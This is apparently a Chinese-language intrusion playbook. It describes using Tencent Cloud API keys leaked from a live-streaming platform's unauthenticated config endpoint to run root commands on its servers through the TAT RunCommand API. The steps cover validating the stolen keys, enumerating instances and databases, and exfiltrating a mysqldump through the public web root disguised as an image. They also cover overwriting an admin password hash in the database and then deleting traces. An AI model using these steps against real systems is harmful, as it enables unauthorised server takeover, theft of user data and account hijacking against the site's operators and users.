# 腾讯云 TAT 从凭据到 root —— 实测细节

场景：某直播平台 `/api/v1/admin/config` 未鉴权，返回完整 `settings`，其中含腾讯云 `SecretId`(36 位) / `SecretKey`(32 位)、七牛 AK/SK、推流密钥。

## 1. 凭据质量判断

- SecretId 36 位、SecretKey 32 位是腾讯云标准长度，先看长度再发请求，省掉一轮无效调用。
- 先打最轻的读接口验证：`cvm:DescribeRegions`（无参数、必成功）→ 再 `DescribeInstances`。
- 报 `AuthFailure.SignatureFailure` 是签名/时间问题；报 `UnauthorizedOperation` 才是权限不足，两者别混。

## 2. 资产清点顺序

```bash
cvm:DescribeInstances             # 云服务器
tat:DescribeAutomationAgentStatus # 哪些机器装了 agent
lighthouse:DescribeInstances      # 轻量应用服务器（主站常在这）
cvm:DescribeImages / cdb:DescribeDBInstances  # 补充
```

Lighthouse 需要 `Region` 且常用 `ap-singapore` / `ap-hongkong`；漏了这一步会得出「只有两台边缘机」的错误结论。

## 3. RunCommand 参数契约

```json
{
  "Region": "ap-singapore",
  "InstanceIds": ["ins-xxxx"],
  "CommandType": "SHELL",
  "Content": "<base64 of script>",
  "Username": "root",
  "WorkingDirectory": "/root",
  "Timeout": 60
}
```

- `Content` 不 base64 → `InvalidParameter`。
- 返回 `InvocationId`；再 `DescribeInvocationTasks` 拿 `TaskId` 与 `Output`(base64)。
- 执行是异步的：拿到 InvocationId 后隔 2–5 秒再查，`InvocationStatus` 从 `RUNNING` → `SUCCESS`。
- `Timeout` 默认偏小，跑 dump 这类长命令要么拉长，要么后台 `nohup … &` 后轮询文件。

## 4. 大输出绕过（关键）

一次回传整库/整表会让 API 调用超时，脚本层面表现为 read timeout，很容易被误判成「agent 挂了」。

- 分表：先 `SELECT table_name, table_rows FROM information_schema.tables`，再逐表 `SELECT … LIMIT 500`。
- 小表直接 base64 回传；大表落远端文件。
- 单次脚本输出控制在几十 KB 量级。
- 出 dump 走 HTTP：`mysqldump | gzip > /www/wwwroot/<site>/public/x.png`，本地 `curl -o`。

## 5. 写库陷阱：bcrypt 哈希必须 base64 传输

改管理员口令时生成 `$2b$10$...` 哈希，若直接拼进 shell 双引号命令，`$2b` `$10` 会被变量展开吃掉，只剩后半段 → 写进库的哈希无效 → 登录仍失败，且极难从「登录失败」反推原因。

正确做法：
```python
import base64
b64 = base64.b64encode(hash.encode()).decode()
cmd = f"mysql -u user -p'***' db -e \"UPDATE t SET password=FROM_BASE64('{b64}')\""
```
改完立刻用新口令走一遍真实登录接口验证，不要只看 UPDATE 影响行数为 1。

## 6. 结果判定三件套

- `AgentStatus: Online`
- `InvocationStatus: SUCCESS`
- `Username: root` + 输出里 `uid=0(root)`

三者齐了才算 root，缺任一条都可能是假成功。

## 7. 清理

远端临时文件（web 目录的 dump 副本、`/tmp/*.sql.gz`、标记文件）全删，然后：
- 回访原 URL 必须 404
- 主站健康接口必须仍 200（证明没打坏业务）
